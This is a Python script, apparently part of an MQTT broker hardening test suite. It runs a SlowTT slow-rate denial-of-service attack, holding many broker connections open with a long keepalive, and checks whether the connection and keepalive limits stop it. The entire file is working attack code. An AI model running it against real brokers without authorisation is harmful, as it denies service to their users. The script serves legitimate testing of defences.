#!/usr/bin/env python3
"""ATTACK 7 - SlowTT (slow-rate connection-holding DoS).

Threat (Hadded et al., 2022): instead of flooding, the attacker opens many
connections with a large KeepAlive and sends a PINGREQ just before the timer
expires, holding connection slots open cheaply with low traffic.

This script opens N connections, sets a long keepalive, and keeps them
minimally alive to occupy broker slots.

Expected:  C0 -> many idle connections held; slots consumed.
           C3 -> max_connections caps concurrent connections; max_keepalive
                 forces a shorter keepalive so dead slots are reclaimed.

Usage:  python3 07_slowtt.py [connections] [hold_seconds] [keepalive]
        defaults: 60 connections, hold 20s, keepalive 240s
"""
import sys
import time
import threading
from common import make_client, HOST, PORT, target_str

CONNS = int(sys.argv[1]) if len(sys.argv) > 1 else 60
HOLD = int(sys.argv[2]) if len(sys.argv) > 2 else 20
KEEPALIVE = int(sys.argv[3]) if len(sys.argv) > 3 else 240

held = [0]
refused = [0]
lock = threading.Lock()
clients = []


def one(idx):
    c = make_client(f"slow-{idx}")
    try:
        c.connect(HOST, PORT, keepalive=KEEPALIVE)
        c.loop_start()
        clients.append(c)
        with lock:
            held[0] += 1
    except Exception:
        with lock:
            refused[0] += 1


def main():
    print(f"[slowtt] target {target_str()}  {CONNS} conns, keepalive="
          f"{KEEPALIVE}s, hold {HOLD}s")
    threads = [threading.Thread(target=one, args=(i,)) for i in range(CONNS)]
    for t in threads:
        t.start()
        time.sleep(0.02)
    for t in threads:
        t.join()
    print(f"[slowtt] {held[0]} connections held, {refused[0]} refused "
          f"(refused => max_connections working)")
    time.sleep(HOLD)
    for c in clients:
        try:
            c.loop_stop(); c.disconnect()
        except Exception:
            pass
    print(f"[slowtt] RESULT: peak {held[0]} slots held for {HOLD}s")


if __name__ == "__main__":
    main()
